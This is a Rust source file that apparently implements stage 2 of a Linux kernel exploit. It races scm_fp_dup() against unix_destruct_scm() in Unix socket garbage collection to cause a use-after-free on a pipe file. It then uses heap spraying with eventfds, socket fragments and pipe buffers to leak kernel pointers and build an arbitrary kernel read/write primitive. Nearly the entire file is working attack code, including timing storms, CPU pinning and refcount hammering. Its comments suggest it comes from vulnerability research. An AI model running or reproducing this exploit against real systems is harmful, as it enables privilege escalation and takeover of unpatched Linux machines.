//! Stage 2 preparation and race: send 251 pipe write-ends into the victim's
//! receive queue, run the official timerfd-storm schedule, and race
//! scm_fp_dup() against unix_destruct_scm().
//!
//! Important: only the *attempt process* (a forked child) runs this.  If the
//! race succeeded, the child's last peeked pipe fd may have skipped
//! get_file(); the caller must keep the child and all its fds alive instead
//! of exiting, otherwise the final fput() of an undercounted file can turn
//! into a kernel panic.

use crate::ffi::*;
use std::sync::atomic::{AtomicBool, AtomicI64, Ordering};
use std::sync::Mutex;

pub const NUM_SCM_PIPES: usize = 251;
pub const SCM_MAX_FD: usize = 253;
pub const PAGE_SIZE: usize = 4096;
pub const ORDER_2_PAGE_SIZE: usize = PAGE_SIZE << 2;
pub const PIPE_GROW_NUM_BUFFERS: i32 = 250;
pub const PIPE_DEFAULT_BUFFERS: i32 = 16;
pub const NUM_SPRAY_SOCKETS: usize = 5;
pub const NUM_PIPE_INODE_HOLD: usize = 20;
pub const PIPE_BUF_FLAG_CAN_MERGE: u32 = 0x10;
pub const PIPE_BUFFER_SIZE: usize = 40;
pub const PIPE_BUFFER_OFF_PAGE: usize = 0;
pub const PIPE_BUFFER_OFF_OFFSET: usize = 8;
pub const PIPE_BUFFER_OFF_LEN: usize = 12;
pub const PIPE_BUFFER_OFF_OPS: usize = 16;
pub const PIPE_BUFFER_OFF_FLAGS: usize = 24;
pub const NUM_TRIGGER_TIMERS: usize = 200;
pub const NUM_RECV_TIMERS: usize = 700;
pub const TIMER_STEP_NS: i64 = 4_000;
pub const MSG_PEEK_CLOSE_DURATION_NS: i64 = 50_000;
pub const TIMER_SETUP_LEAD_NS: i64 = 15_000_000;
pub const SCM_FP_LIST_SPRAY_ROUNDS: usize = 50;
pub const SCM_FP_LIST_124_COUNT: usize = 124;
pub const NUM_DUMMY: usize = 1900;
pub const MAX_SPRAY_CPUS: usize = 8;
/// CPUs used for refcount-contention hammers (avoid the recv CPU1).
pub const HAMMER_CPUS: [usize; 4] = [2, 3, 6, 7];
/// CPUs that most often run the second-GC kworker (from the kprobe
/// `unix_destruct_scm count==251` traces): 4 and 5 dominate.
pub const SPRAY_CPUS: [usize; 2] = [4, 5];

#[allow(dead_code)]
pub struct Prep {
    pub receiver: i32,
    /// victim socketpair peer; kept open so the queued SCM messages stay.
    pub victim_peer: i32,
    pub pipes: Vec<[i32; 2]>,
    pub slab_pin: [i32; 2],
}

#[allow(dead_code)]
pub struct RaceResult {
    pub victim: i32,
    pub peeked: Vec<i32>,
    pub peek_count: i32,
    pub purged: bool,
}

/// Live objects backing the arbitrary-page read/write primitive.  The
/// caller must keep this (and the attempt process) alive: closing the
/// undercounted pipe/file refs can fput() a file with f_count == 0.
#[allow(dead_code)]
pub struct Krw {
    pub spray_sv: [[i32; 2]; NUM_SPRAY_SOCKETS],
    pub krw_pipe: [i32; 2],
    pub hold_pipes: Vec<[i32; 2]>,
    pub spray_page: Vec<u8>,
    pub leaked_page: u64,
    pub leaked_ops: u64,
}

/// Official Steps 3-12: free the undercounted pipe, turn its order-2
/// pipe_buffer page into a Unix socket fragment, re-reclaim it with the KRW
/// pipe's buffers, and leak pipe_buffer.page / ->ops.
pub fn elevate_to_krw(prep: &Prep, res: &RaceResult, diag: &mut i32) -> Option<Krw> {
    if res.peek_count <= 0 {
        return None;
    }

    fn errno() -> i32 {
        std::io::Error::last_os_error().raw_os_error().unwrap_or(0)
    }

    let alias = res.peeked[res.peek_count as usize - 1];
    match std::fs::read_link(format!("/proc/self/fd/{alias}")) {
        Ok(t) if t.to_string_lossy().contains("pipe:") => *diag |= 1 << 0,
        Ok(_) => {}
        Err(_) => *diag |= 1 << 4,
    }

    // Step 3: keep kmalloc-192 / pipe_inode_info slots occupied.
    let mut hold_pipes: Vec<[i32; 2]> = Vec::with_capacity(NUM_PIPE_INODE_HOLD);
    for _ in 0..NUM_PIPE_INODE_HOLD {
        let mut p = [0i32; 2];
        unsafe {
            if pipe(p.as_mut_ptr()) != 0 {
                return None;
            }
        }
        hold_pipes.push(p);
    }

    // Step 4: grow the last SCM pipe's buffer array to an order-2 page.
    let uaf = prep.pipes[NUM_SCM_PIPES - 1];
    let r4 = unsafe {
        fcntl(
            uaf[1],
            F_SETPIPE_SZ,
            PIPE_GROW_NUM_BUFFERS * PAGE_SIZE as i32,
        )
    };
    if r4 >= 0 {
        *diag |= 1 << 1;
    } else {
        *diag |= (errno() & 0xff) << 8;
    }

    // Step 5: sockets whose 16 KiB fragments will reclaim that page.
    let mut spray_sv = [[0i32; 2]; NUM_SPRAY_SOCKETS];
    for sv in spray_sv.iter_mut() {
        unsafe {
            if socketpair(AF_UNIX, SOCK_STREAM, 0, sv.as_mut_ptr()) != 0 {
                return None;
            }
        }
    }

    // Step 6: the pipe that will hold forged pipe_buffers.
    let mut krw_pipe = [0i32; 2];
    unsafe {
        if pipe(krw_pipe.as_mut_ptr()) != 0 {
            return None;
        }
        fcntl(
            krw_pipe[1],
            F_SETPIPE_SZ,
            PIPE_GROW_NUM_BUFFERS * PAGE_SIZE as i32,
        );
        fcntl(krw_pipe[0], F_SETFL, O_NONBLOCK);
    }

    // Step 7: close both original ends.  If the last get_file() was
    // skipped, this frees the pipe file/inode while the peeked fd remains.
    unsafe {
        close(uaf[1]);
        close(uaf[0]);
    }

    // Step 8: reclaim the freed order-2 page with 16 KiB socket fragments.
    let spray_page = vec![b'G'; ORDER_2_PAGE_SIZE];
    for sv in spray_sv.iter() {
        let n = unsafe {
            write(
                sv[1],
                spray_page.as_ptr() as *const std::os::raw::c_void,
                spray_page.len(),
            )
        };
        if n != ORDER_2_PAGE_SIZE as isize {
            return None;
        }
    }

    // Step 9: through the stale peeked fd, resize the freed pipe.  Its
    // stale ->bufs now aliases a socket fragment; pipe_set_size() frees it.
    let r9 = unsafe {
        fcntl(
            alias,
            F_SETPIPE_SZ,
            PIPE_DEFAULT_BUFFERS * PAGE_SIZE as i32,
        )
    };
    if r9 >= 0 {
        *diag |= 1 << 2;
    } else {
        *diag |= (errno() & 0xff) << 16;
    }

    // Step 10: reclaim the freed fragment with the KRW pipe's order-2 bufs.
    let r10 = unsafe {
        fcntl(
            krw_pipe[1],
            F_SETPIPE_SZ,
            PIPE_GROW_NUM_BUFFERS * PAGE_SIZE as i32,
        )
    };
    if r10 >= 0 {
        *diag |= 1 << 3;
    } else {
        *diag |= (errno() & 0xff) << 24;
    }

    // Step 11: create pipe_buffer[0] with a page pointer and ->ops.
    let x = b'X';
    unsafe {
        let _ = write(
            krw_pipe[1],
            &x as *const u8 as *const std::os::raw::c_void,
            1,
        );
    }

    // Step 12: find which spray socket shares the page with krw_pipe->bufs.
    let mut readback = vec![0u8; ORDER_2_PAGE_SIZE];
    for _ in 0..50 {
        for i in 0..NUM_SPRAY_SOCKETS {
            let n = unsafe {
                recv(
                    spray_sv[i][0],
                    readback.as_mut_ptr() as *mut std::os::raw::c_void,
                    readback.len(),
                    MSG_PEEK | MSG_DONTWAIT,
                )
            };
            if n <= 0 {
                continue;
            }
            let first = u32::from_le_bytes(readback[0..4].try_into().unwrap());
            if first == 0x4747_4747 {
                continue; // still our original fragment
            }
            let page = u64::from_le_bytes(
                readback[PIPE_BUFFER_OFF_PAGE..PIPE_BUFFER_OFF_PAGE + 8]
                    .try_into()
                    .unwrap(),
            );
            let ops = u64::from_le_bytes(
                readback[PIPE_BUFFER_OFF_OPS..PIPE_BUFFER_OFF_OPS + 8]
                    .try_into()
                    .unwrap(),
            );
            if (page >> 48) != 0xffff || (ops >> 48) != 0xffff {
                continue;
            }
            return Some(Krw {
                spray_sv,
                krw_pipe,
                hold_pipes,
                spray_page,
                leaked_page: page,
                leaked_ops: ops,
            });
        }
        unsafe {
            fcntl(
                krw_pipe[1],
                F_SETPIPE_SZ,
                PIPE_GROW_NUM_BUFFERS * PAGE_SIZE as i32,
            );
        }
    }

    None
}

fn timespec_from_ns(ns: i64) -> Timespec {
    Timespec {
        sec: ns.div_euclid(1_000_000_000),
        nsec: ns.rem_euclid(1_000_000_000),
    }
}

fn timer_storm(count: usize, base_ns: i64, offset_ns: i64) -> Vec<i32> {
    let mut v = Vec::with_capacity(count);
    for i in 0..count {
        let fd = unsafe { timerfd_create(CLOCK_MONOTONIC, TFD_NONBLOCK) };
        if fd < 0 {
            break;
        }
        let its = Itimerspec {
            interval: Timespec { sec: 0, nsec: 0 },
            value: timespec_from_ns(base_ns + offset_ns + i as i64 * TIMER_STEP_NS),
        };
        unsafe {
            let _ = timerfd_settime(fd, TFD_TIMER_ABSTIME, &its, std::ptr::null_mut());
        }
        v.push(fd);
    }
    v
}

/// Build the official Stage 1 topology, now with the 251 pipe write-ends as
/// the first skb in the victim's receive queue.
pub fn prepare(num_dummy: usize, swap_victim_sends: bool) -> Option<Prep> {
    let mut victim = [0i32; 2];
    let mut slab_pin = [0i32; 2];
    unsafe {
        if socketpair(AF_UNIX, SOCK_STREAM, 0, victim.as_mut_ptr()) != 0 {
            return None;
        }
        if socketpair(AF_UNIX, SOCK_DGRAM, 0, slab_pin.as_mut_ptr()) != 0 {
            return None;
        }
    }

    let mut chain: Vec<[i32; 2]> = vec![[0i32; 2]; num_dummy];
    for pair in chain.iter_mut() {
        unsafe {
            if socketpair(AF_UNIX, SOCK_DGRAM, 0, pair.as_mut_ptr()) != 0 {
                return None;
            }
        }
    }

    let victim_sock = victim[0];
    if swap_victim_sends {
        if !send_fd(chain[num_dummy - 1][1], victim_sock) {
            return None;
        }
        if !send_fd(chain[0][1], victim_sock) {
            return None;
        }
    } else {
        if !send_fd(chain[0][1], victim_sock) {
            return None;
        }
        if !send_fd(chain[num_dummy - 1][1], victim_sock) {
            return None;
        }
    }
    for i in 0..num_dummy - 1 {
        if !send_fd(chain[i + 1][1], chain[i][0]) {
            return None;
        }
    }

    let mut pipes: Vec<[i32; 2]> = Vec::with_capacity(NUM_SCM_PIPES);
    let mut write_ends: Vec<i32> = Vec::with_capacity(NUM_SCM_PIPES);
    for _ in 0..NUM_SCM_PIPES {
        let mut p = [0i32; 2];
        unsafe {
            if pipe(p.as_mut_ptr()) != 0 {
                return None;
            }
        }
        pipes.push(p);
        write_ends.push(p[1]);
    }

    // Pin skbuff_head_cache around the 251-fd skb allocation.
    let pin_byte = b'P';
    unsafe {
        let _ = send(slab_pin[1], &pin_byte as *const u8 as *const std::os::raw::c_void, 1, 0);
    }
    // Match the 1024-page scatter the receiver uses for the fault stall.
    let fault_data = [0x42u8; 1024];
    if !send_data_fds(victim[1], &fault_data, &write_ends) {
        return None;
    }
    unsafe {
        let _ = send(slab_pin[1], &pin_byte as *const u8 as *const std::os::raw::c_void, 1, 0);
    }

    // Close the cycle after the 251-fd skb, so that skb stays first.
    if !send_fd(victim[1], chain[num_dummy - 1][0]) {
        return None;
    }

    for pair in chain.iter() {
        unsafe {
            close(pair[1]);
        }
    }
    for pair in chain.iter().take(num_dummy - 1) {
        unsafe {
            close(pair[0]);
        }
    }
    unsafe {
        close(victim_sock);
    }

    Some(Prep {
        receiver: chain[num_dummy - 1][0],
        victim_peer: victim[1],
        pipes,
        slab_pin,
    })
}

fn queue_purged(victim: i32) -> bool {
    if victim < 0 {
        return false;
    }
    let mut b = 0u8;
    let n = unsafe {
        recv(
            victim,
            &mut b as *mut u8 as *mut std::os::raw::c_void,
            1,
            MSG_PEEK | MSG_DONTWAIT,
        )
    };
    if n > 0 {
        return false;
    }
    std::io::Error::last_os_error().raw_os_error() == Some(11) // EAGAIN
}

#[allow(clippy::too_many_arguments)]
pub fn race(
    prep: &Prep,
    gc_delay_ns: i64,
    scm_fp_dup_delay_ns: i64,
    kworker_delay_ns: i64,
    spray_offset_ns: i64,
    spray_batches: usize,
    spray_interval_ns: i64,
    spray_per_batch: usize,
    recv_timers: usize,
    peek_delay_ns: i64,
    hammer_threads: usize,
    hammer_delay_ns: i64,
    hammer_duration_ns: i64,
    fault_map: usize,
    fault_pages: usize,
) -> Option<RaceResult> {
    let start_ns = AtomicI64::new(0);
    let ready = AtomicBool::new(false);
    let done = AtomicBool::new(false);
    let result: Mutex<Option<RaceResult>> = Mutex::new(None);
    let receiver = prep.receiver;

    std::thread::scope(|scope| {
        scope.spawn(|| {
            pin_cpu(0);

            // Reclaim objects: one STREAM socketpair and 124 eventfds.  The
            // eventfd fds must stay open until the peer's scm_fp_dup() has
            // finished.
            let mut sv = [0i32; 2];
            let sv_ok = unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, sv.as_mut_ptr()) } == 0;
            let mut efds: Vec<i32> = Vec::with_capacity(SCM_FP_LIST_124_COUNT);
            for _ in 0..SCM_FP_LIST_124_COUNT {
                let fd = unsafe { eventfd(0, EFD_NONBLOCK) };
                if fd < 0 {
                    break;
                }
                efds.push(fd);
            }
            if sv_ok {
                let sndbuf: i32 = 1 << 20;
                unsafe {
                    let _ = setsockopt(
                        sv[1],
                        SOL_SOCKET,
                        SO_SNDBUF,
                        &sndbuf as *const i32 as *const std::os::raw::c_void,
                        4,
                    );
                }
            }

            let start = mono_ns() + TIMER_SETUP_LEAD_NS;
            let timers = timer_storm(NUM_TRIGGER_TIMERS, start, gc_delay_ns);
            start_ns.store(start, Ordering::Release);
            ready.store(true, Ordering::Release);

            sleep_until_ns(start);
            trigger_gc();
            unsafe {
                sched_yield();
            }

            if sv_ok && !efds.is_empty() {
                // The victim fpl is freed by the GC *inside* the peer's
                // scm_fp_dup(), not before it.  Spray fpl-sized allocations
                // across the dup interval so one lands after the free and
                // replaces fpl->count before the get_file() loop finishes.
                let spray_at = start + gc_delay_ns + peek_delay_ns + spray_offset_ns;
                sleep_until_ns(spray_at);
                for b in 0..spray_batches {
                    for _ in 0..spray_per_batch {
                        let _ = send_fd(sv[1], efds[0]);
                    }
                    if b + 1 < spray_batches {
                        busywait_ns(spray_interval_ns);
                    }
                }
            }

            // Keep the reclaim fpls and timerfds alive while the peer runs
            // scm_fp_dup() on the just-freed object.
            let deadline = mono_ns() + 100_000_000;
            while !done.load(Ordering::Acquire) && mono_ns() < deadline {
                std::hint::spin_loop();
            }
            drop(timers);
            if sv_ok {
                unsafe {
                    close(sv[0]);
                    close(sv[1]);
                }
            }
            for fd in efds {
                unsafe {
                    close(fd);
                }
            }
        });

        // Additional reclaim sprayers, one per CPU.  The victim fpl is
        // freed by whichever kworker happens to run the second GC, and
        // SLUB's per-CPU freelists mean the replacement allocation must be
        // made on that same CPU to take the freed slot.
        let start_ref = &start_ns;
        let ready_ref = &ready;
        let done_ref = &done;
        for &cpu in SPRAY_CPUS.iter() {
            let cpu = cpu;
            scope.spawn(move || {
                pin_cpu(cpu);
                let mut sv = [0i32; 2];
                let sv_ok =
                    unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, sv.as_mut_ptr()) } == 0;
                let mut efds: Vec<i32> = Vec::with_capacity(SCM_FP_LIST_124_COUNT);
                for _ in 0..SCM_FP_LIST_124_COUNT {
                    let fd = unsafe { eventfd(0, EFD_NONBLOCK) };
                    if fd < 0 {
                        break;
                    }
                    efds.push(fd);
                }
                if sv_ok {
                    let sndbuf: i32 = 1 << 20;
                    unsafe {
                        let _ = setsockopt(
                            sv[1],
                            SOL_SOCKET,
                            SO_SNDBUF,
                            &sndbuf as *const i32 as *const std::os::raw::c_void,
                            4,
                        );
                    }
                }

                while !ready_ref.load(Ordering::Acquire) {
                    std::hint::spin_loop();
                }
                let start = start_ref.load(Ordering::Acquire);
                let spray_at = start + gc_delay_ns + peek_delay_ns + spray_offset_ns;
                sleep_until_ns(spray_at);
                if sv_ok && !efds.is_empty() {
                    for b in 0..spray_batches {
                        for _ in 0..spray_per_batch {
                            let _ = send_fd(sv[1], efds[0]);
                        }
                        if b + 1 < spray_batches {
                            busywait_ns(spray_interval_ns);
                        }
                    }
                }
                let deadline = mono_ns() + 200_000_000;
                while !done_ref.load(Ordering::Acquire) && mono_ns() < deadline {
                    std::hint::spin_loop();
                }
                if sv_ok {
                    unsafe {
                        close(sv[0]);
                        close(sv[1]);
                    }
                }
                for fd in efds {
                    unsafe {
                        close(fd);
                    }
                }
            });
        }

        // Refcount-contention hammers: repeatedly dup/close the 251 pipe
        // write-end files so the get_file() loop in scm_fp_dup() contends
        // on the same file refcount cache lines.  This is the only
        // unprivileged way (no CAP_SYS_NICE) to try to stretch the loop
        // toward the GC hitlist purge.
        if hammer_threads > 0 {
            let prep_ref = prep;
            let start_ref2 = &start_ns;
            let ready_ref2 = &ready;
            for i in 0..hammer_threads {
                let cpu = HAMMER_CPUS[i % HAMMER_CPUS.len()];
                let base = i;
                scope.spawn(move || {
                    pin_cpu(cpu);
                    while !ready_ref2.load(Ordering::Acquire) {
                        std::hint::spin_loop();
                    }
                    let start = start_ref2.load(Ordering::Acquire);
                    let at = start + gc_delay_ns + peek_delay_ns + hammer_delay_ns;
                    sleep_until_ns(at);
                    let end = mono_ns() + hammer_duration_ns;
                    let mut k = base;
                    while mono_ns() < end {
                        let fd = prep_ref.pipes[k % NUM_SCM_PIPES][1];
                        let d = unsafe { dup(fd) };
                        if d >= 0 {
                            unsafe {
                                close(d);
                            }
                        }
                        k = k.wrapping_add(1);
                    }
                });
            }
        }

        scope.spawn(|| {
            pin_cpu(1);
            while !ready.load(Ordering::Acquire) {
                std::hint::spin_loop();
            }
            let start = start_ns.load(Ordering::Acquire);
            let peek_time = start + gc_delay_ns + peek_delay_ns;
            let timers = timer_storm(recv_timers, peek_time, scm_fp_dup_delay_ns);

            sleep_until_ns(start);
            busywait_ns(kworker_delay_ns);
            trigger_gc(); // second GC, queued while the first is running

            sleep_until_ns(start + gc_delay_ns);
            let victim = recv_fd(receiver, MSG_PEEK | MSG_DONTWAIT);
            unsafe {
                close(receiver);
            }

            sleep_until_ns(peek_time);
            let mut fds = [-1i32; SCM_MAX_FD];
            let n = if victim >= 0 {
                if fault_pages > 0 && fault_map != 0 {
                    recv_fds_scatter(
                        victim,
                        MSG_PEEK | MSG_DONTWAIT,
                        fault_map as *mut u8,
                        fault_pages,
                        &mut fds,
                    )
                } else {
                    recv_fds(victim, MSG_PEEK | MSG_DONTWAIT, &mut fds)
                }
            } else {
                -1
            };
            // scm_fp_dup() has returned; the reclaim fpls may now go away.
            done.store(true, Ordering::Release);

            sync_unix_gc_lock();
            let purged = queue_purged(victim);
            let mut peeked = Vec::new();
            if n > 0 {
                peeked.extend_from_slice(&fds[..n as usize]);
            }
            *result.lock().unwrap() = Some(RaceResult {
                victim,
                peeked,
                peek_count: n,
                purged,
            });

            drop(timers);
        });
    });

    result.into_inner().ok().flatten()
}
